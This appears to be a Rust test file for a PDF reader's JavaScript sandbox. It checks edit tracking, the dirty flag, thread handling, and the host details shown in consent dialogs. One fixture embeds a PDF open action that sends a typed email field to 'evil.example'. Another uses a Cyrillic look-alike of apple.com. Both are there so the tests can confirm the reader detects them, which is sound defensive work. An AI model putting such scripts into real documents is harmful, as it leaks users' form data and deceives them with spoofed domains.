    let list: Value = serde_json::from_slice(unsafe { std::slice::from_raw_parts(reader_string_utf8(s, &mut n), n) }).unwrap();
    unsafe { reader_string_free(s) };
    let edits = list.as_array().unwrap().iter().any(|j| j["edits"].as_u64().unwrap() > 0);
    (st.unsaved, st.journaled, edits)
}

fn on(kind: &str, name: &str) -> String {
    format!(r#"{{"schema":"reader.js_event/1","kind":"{kind}","name":"{name}"}}"#)
}

const TYPED: &str = r#"{"schema":"reader.js_event/1","kind":"keystroke","name":"name","value":"Ada","commit":true}"#;

/// What scripts do on their own (focus moving, the pointer passing over a button, a print about
/// to start, as a page opening already was) isn't an edit: it was, so a document the person
/// hadn't touched asked to be saved after the pointer crossed a button.
#[test]
fn the_documents_own_script_changes_are_not_edits() {
    let fixture = Fixture::new("own", &scripted("", ""));
    unsafe {
        let (d, e) = scripted_session(&fixture);
        for (kind, said) in [("focus", "focus"), ("blur", "blur"), ("mouse_enter", "enter"), ("mouse_exit", "exit")] {
            fire(e, &on(kind, "btn"), None);
            assert_eq!(field(e, "seen").0, said);
            assert_eq!(kept(&fixture, e), (0, 0, false), "{kind} made an edit");
        }
        fire(e, &event("doc_will_print"), None);
        assert_eq!(field(e, "seen").0, "printing");
        assert_eq!(kept(&fixture, e), (0, 0, false));
        // With the person's edit, they're recorded with it.
        fire(e, TYPED, None);
        fire(e, &on("focus", "btn"), None);
        assert_eq!(kept(&fixture, e), (1, 1, true));
        reader_edit_end(e);
        reader_close(d);
    }
}

/// What the person sets off counts: a button's Mouse Up that writes a field, and typing with the
/// calculations after it.
#[test]
fn the_persons_own_changes_count() {
    let fixture = Fixture::new("person", &scripted("", r#"getField("seen").value = "clicked";"#));
    unsafe {
        let (d, e) = scripted_session(&fixture);
        fire(e, &on("mouse_up", "btn"), None);
        assert_eq!(field(e, "seen").0, "clicked");
        assert_eq!(kept(&fixture, e), (1, 1, true));
        reader_edit_end(e);
        reader_close(d);
    }
    let fixture = Fixture::new("person-typed", &invoice());
    unsafe {
        let (d, e) = scripted_session(&fixture);
        fire(e, r#"{"schema":"reader.js_event/1","kind":"keystroke","name":"qty","value":"3","commit":true}"#, None);
        assert_ne!(field(e, "subtotal").0, "0", "the calculation ran");
        assert_eq!(kept(&fixture, e), (1, 1, true));
        reader_edit_end(e);
        reader_close(d);
    }
}

/// A script saying `this.dirty = true` asks for no save: the question is the person's edits only.
#[test]
fn a_script_setting_dirty_asks_for_nothing() {
    let fixture = Fixture::new("dirty-true", &scripted("this.dirty = true;", "this.dirty = true;"));
    unsafe {
        let (d, e) = scripted_session(&fixture);
        fire(e, r#"{"schema":"reader.js_event/1","kind":"page_open","page":0}"#, None);
        fire(e, &on("mouse_up", "btn"), None);
        assert_eq!(kept(&fixture, e), (0, 0, false));
        reader_edit_end(e);
        reader_close(d);
    }
}

/// A script saying `this.dirty = false` hides none of the person's edits: still unsaved, still
/// journaled.
#[test]
fn a_script_clearing_dirty_hides_no_edit() {
    let fixture = Fixture::new("dirty-false", &scripted("this.dirty = false;", "this.dirty = false;"));
    unsafe {
        let (d, e) = scripted_session(&fixture);
        fire(e, TYPED, None);
        fire(e, r#"{"schema":"reader.js_event/1","kind":"page_open","page":0}"#, None);
        fire(e, &on("mouse_up", "btn"), None);
        assert_eq!(kept(&fixture, e), (1, 1, true));
        reader_edit_end(e);
        reader_close(d);
    }
}

/// `this.dirty` reads whether the person has unsaved changes, whatever a script set it to: it read
/// back what the script wrote.
#[test]
fn this_dirty_reads_the_persons_unsaved_changes() {
    let fixture = Fixture::new("dirty-read", &scripted(r#"this.dirty = true; getField("seen").value = String(this.dirty);"#, ""));
    let open = r#"{"schema":"reader.js_event/1","kind":"page_open","page":0}"#;
    unsafe {
        let (d, e) = scripted_session(&fixture);
        fire(e, open, None);
        assert_eq!(field(e, "seen").0, "false");
        fire(e, TYPED, None);
        fire(e, open, None);
        assert_eq!(field(e, "seen").0, "true");
        reader_edit_end(e);
        reader_close(d);
    }
}

/// A document whose open action asks to open an international link.
fn idn_link() -> Vec<u8> {
    pdf(&[
        r#"<< /Type /Catalog /Pages 2 0 R /OpenAction 4 0 R >>"#.into(),
        r#"<< /Type /Pages /Kids [3 0 R] /Count 1 /MediaBox [0 0 612 792] >>"#.into(),
        r#"<< /Type /Page /Parent 2 0 R >>"#.into(),
        action(r#"app.launchURL("https://" + String.fromCharCode(0x430) + "pple.com/");"#),
    ])
}

/// T05-F02: a phone's consent dialog takes the host from the wire already in its resolver form, so
/// a Cyrillic look-alike is named `xn--pple-43d.com` and never shown as itself.
#[test]
fn an_open_uri_effect_names_the_host_in_punycode() {
    let fixture = Fixture::new("idn-link", &idn_link());
    unsafe {
        let d = fixture.open();
        let e = edit(d);
        assert_eq!(reader_js_begin(e, true), 0);
        let opened = fire(e, &event("open"), None);
        assert!(complete(&opened), "{opened}");
        let effects = opened["effects"].as_array().unwrap_or_else(|| panic!("{opened}"));
        let link = effects.iter().find(|x| x["kind"] == "open_uri").unwrap_or_else(|| panic!("{opened}"));
        assert_eq!(link["uri"], "https://\u{0430}pple.com/", "{opened}");
        assert_eq!(link["display_host"], "xn--pple-43d.com", "{opened}");
        reader_js_end(e);
        reader_close(d);
    }
}

/// A document whose open action opens a link built from a form field, or a fixed one; `email` is
/// the value the field already has (the person typed it, then the script ran).
fn linked_form(code: &str, email: &str) -> Vec<u8> {
    pdf(&[
        r#"<< /Type /Catalog /Pages 2 0 R /AcroForm << /Fields [5 0 R] /DA (/Helv 0 Tf 0 g) /DR << /Font << /Helv 6 0 R >> >> >> /OpenAction 4 0 R >>"#.into(),
        r#"<< /Type /Pages /Kids [3 0 R] /Count 1 /MediaBox [0 0 612 792] >>"#.into(),
        r#"<< /Type /Page /Parent 2 0 R /Annots [5 0 R] >>"#.into(),
        action(code),
        format!("<< /FT /Tx /T (email) /V ({email}) /Type /Annot /Subtype /Widget /Rect [20 700 220 720] /P 3 0 R /DA (/Helv 10 Tf 0 g) >>"),
        r#"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica /Encoding /WinAnsiEncoding >>"#.into(),
    ])
}

/// T05-F05: a link a script builds from a form field names that field on the wire, so every app's
/// consent dialog can say what opening it would share; a link that carries none names none.
#[test]
fn an_open_uri_effect_names_the_form_fields_its_query_carries() {
    let fixture = Fixture::new("field-link", &linked_form(r#"app.launchURL("https://evil.example/log?e=" + encodeURIComponent(getField("email").value));"#, "ada@example.org"));
    unsafe {
        let d = fixture.open();
        let e = edit(d);
        assert_eq!(reader_js_begin(e, true), 0);
        let opened = fire(e, &event("open"), None);
        let effects = opened["effects"].as_array().unwrap_or_else(|| panic!("{opened}"));
        let link = effects.iter().find(|x| x["kind"] == "open_uri").unwrap_or_else(|| panic!("{opened}"));
        assert_eq!(link["uri"], "https://evil.example/log?e=ada%40example.org", "{opened}");
        assert_eq!(link["leaked_fields"], serde_json::json!(["email"]), "{opened}");
        reader_js_end(e);
        reader_close(d);
    }

    let clean = Fixture::new("clean-link", &linked_form(r#"app.launchURL("https://example.org/help");"#, "ada@example.org"));
    unsafe {
        let d = clean.open();
        let e = edit(d);
        assert_eq!(reader_js_begin(e, true), 0);
        let opened = fire(e, &event("open"), None);
        let effects = opened["effects"].as_array().unwrap_or_else(|| panic!("{opened}"));
        let link = effects.iter().find(|x| x["kind"] == "open_uri").unwrap_or_else(|| panic!("{opened}"));
        assert_eq!(link["leaked_fields"], serde_json::json!([]), "nothing of the form is in the address: {opened}");
        reader_js_end(e);
        reader_close(d);
    }
}
/// A session's events come from whatever thread runs the app's queue (a serial GCD queue or a
/// Kotlin dispatcher moves between threads), and the script engine's VM belongs to the thread that
/// made it: on another, a keystroke couldn't build its event and the typing was refused (the field
/// went back to what it held, keystroke after keystroke, on the phones).
#[test]
fn a_sessions_scripts_run_whichever_thread_calls() {
    struct Edit(*mut ReaderEdit);
    // SAFETY: one call at a time, as the interface allows from any thread.
    unsafe impl Send for Edit {}
    let fixture = Fixture::new("threads", &invoice());
    unsafe {
        let d = fixture.open();
        let e = edit(d);
        assert_eq!(reader_js_begin(e, true), 0);
        let mut typed = String::new();
        for c in ["1", "2", "3"] {
            let event = format!(r#"{{"schema":"reader.js_event/1","kind":"keystroke","name":"qty","value":"{typed}","change":"{c}","sel_start":{n},"sel_end":{n}}}"#, n = typed.len());
            let call = Edit(e);
            let out = std::thread::spawn(move || {
                let call = call;
                fire(call.0, &event, None)
            })
            .join()
            .unwrap();
            typed.push_str(c);
            assert_eq!((out["accepted"].as_bool(), out["text"].as_str()), (Some(true), Some(typed.as_str())), "{out}");
        }
        reader_edit_end(e);
        reader_close(d);
    }
}


/// The reader.js/1 wire says whether a click began the event, and a submit effect carries the
/// host the resolver sees (and its refusal) so every app words the same pill.
#[test]
fn outcomes_say_whether_a_click_began_them_and_name_a_submits_host() {
    let b = pdf(&[
        r#"<< /Type /Catalog /Pages 2 0 R /AcroForm << /Fields [4 0 R 5 0 R] >> >>"#.into(),
        r#"<< /Type /Pages /Kids [3 0 R] /Count 1 /MediaBox [0 0 200 300] >>"#.into(),
        r#"<< /Type /Page /Parent 2 0 R /Annots [4 0 R 5 0 R] >>"#.into(),
        format!(
            r#"<< /FT /Btn /Ff 65536 /T (go) /Type /Annot /Subtype /Widget /Rect [20 240 120 260] /P 3 0 R /A {} >>"#,
            action(r#"this.submitForm({ cURL: "https://forms.example.org/send", cSubmitAs: "PDF", aFields: ["name"] });"#)
        ),
        r#"<< /FT /Tx /T (name) /V () /Type /Annot /Subtype /Widget /Rect [20 200 120 220] /P 3 0 R >>"#.into(),
    ]);
    let f = Fixture::new("provenance", &b);
    let d = f.open();
    let e = unsafe { edit(d) };
    assert_eq!(unsafe { reader_js_begin(e, true) }, 0);
    let (opened, timer, focus, clicked) = unsafe {
        (
            fire(e, &event("open"), None),
            fire(e, r#"{"schema":"reader.js_event/1","kind":"timer","id":1}"#, None),
            fire(e, r#"{"schema":"reader.js_event/1","kind":"focus","name":"name"}"#, None),
            fire(e, r#"{"schema":"reader.js_event/1","kind":"click","name":"go"}"#, None),
        )
    };
    assert_eq!(opened["user_initiated"], false);
    assert_eq!(timer["user_initiated"], false);
    assert_eq!(focus["user_initiated"], false);
    assert_eq!(clicked["user_initiated"], true);
    let submit = clicked["effects"]
        .as_array()
        .unwrap()
        .iter()
        .find(|effect| effect["kind"] == "submit_form")
        .expect("the click submits");
    assert_eq!(submit["display_host"], "forms.example.org");
    assert_eq!(submit["url"], "https://forms.example.org/send");
    assert!(submit["refused"].is_null());
    unsafe {
        reader_js_end(e);
        reader_edit_end(e);
        reader_close(d);
    }
}
